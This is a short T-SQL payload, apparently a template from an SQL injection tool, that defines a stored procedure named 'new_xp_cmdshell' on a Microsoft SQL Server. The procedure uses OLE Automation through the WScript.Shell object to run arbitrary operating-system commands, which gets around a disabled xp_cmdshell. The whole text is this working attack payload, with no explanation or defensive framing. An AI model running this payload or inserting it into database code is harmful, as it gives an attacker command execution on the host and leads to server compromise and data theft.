DECLARE @%RANDSTR% nvarchar(999);
set @%RANDSTR%='CREATE PROCEDURE new_xp_cmdshell(@cmd nvarchar(4000)) AS DECLARE @ID int,@ret int SET @cmd=''cmd /c ''+@cmd EXEC sp_OACreate ''WScript.Shell'',@ID OUT EXEC sp_OAMethod @ID,''Run'',@ret OUT,@cmd,0,1 EXEC sp_OADestroy @ID';
EXEC master..sp_executesql @%RANDSTR%
